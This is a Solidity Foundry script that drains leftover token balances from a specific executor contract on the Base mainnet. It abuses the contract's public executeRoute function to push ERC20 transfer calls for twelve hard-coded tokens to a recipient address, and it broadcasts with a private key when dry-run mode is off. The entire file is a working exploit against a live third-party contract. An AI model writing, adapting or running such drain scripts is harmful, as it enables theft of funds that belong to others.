// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

interface Vm {
    function envOr(string calldata, bool) external view returns (bool);
    function envUint(string calldata) external view returns (uint256);
    function envAddress(string calldata) external view returns (address);
    function envString(string calldata) external view returns (string memory);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
struct Interaction { address target; uint256 value; bytes callData; }
interface IGluexExecutor { function executeRoute(Interaction[] calldata interactions, IERC20 outputToken) external payable; }

/// @title EX-219 guarded executor drain script. NO-GO dust package (net < $5).
/// Env: RPC_URL, PRIVATE_KEY (broadcast only), RECIPIENT, DRY_RUN (default true).
contract EX219Drain {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant EXEC = 0x6A5eFa07ba90C4E218185ad54E099C070B11e386;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address[12] TOKENS = [
        0xfde4C96c8593536E31F229EA8f37b2ADa2699bb2,
        0x5875eEE11Cf8398102FdAd704C9E96607675467a,
        0xcbB7C0000aB88B473b1f5aFd9ef808440eed33Bf,
        0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913,
        0x417Ac0e078398C154EdFadD9Ef675d30Be60Af93,
        0x50dA645f148798F68EF2d7dB7C1CB22A6819bb2C,
        0xbCbc8cb4D1e8ED048a6276a5E94A3e952660BcbC,
        0xecAc9C5F704e954931349Da37F60E39f515c11c1,
        0xd9aAEc86B65D86f6A7B5B1b0c42FFA531710b6CA,
        0xd4554BEa546EFa83C1E6B389ecac40EA999B3E78,
        0x0b3e328455c4059EEb9e3f84b5543F74E24e7E1b,
        0x50c5725949A6F0c72E6C4a641F24049A917DB0Cb
    ];

    function _build(address recipient) internal view returns (Interaction[] memory ix) {
        uint256 count;
        Interaction[] memory tmp = new Interaction[](12);
        for (uint256 i; i < 12; i++) {
            uint256 bal = IERC20(TOKENS[i]).balanceOf(EXEC);
            if (bal > 0) {
                tmp[count] = Interaction({target: TOKENS[i], value: 0, callData: abi.encodeWithSelector(bytes4(0xa9059cbb), recipient, bal)});
                count++;
            }
        }
        ix = new Interaction[](count);
        for (uint256 i; i < count; i++) ix[i] = tmp[i];
    }

    function run() external {
        bool dry = vm.envOr("DRY_RUN", true);
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL empty");
        address recipient = vm.envAddress("RECIPIENT");
        require(block.chainid == 8453, "chainId != Base 8453");
        Interaction[] memory ix = _build(recipient);
        require(ix.length > 0, "no residual balances");
        if (dry) {
            // Simulate from this contract on local fork; tokens go to recipient
            IGluexExecutor(EXEC).executeRoute(ix, IERC20(WETH));
        } else {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            vm.startBroadcast(pk);
            IGluexExecutor(EXEC).executeRoute(ix, IERC20(WETH));
            vm.stopBroadcast();
        }
    }
}
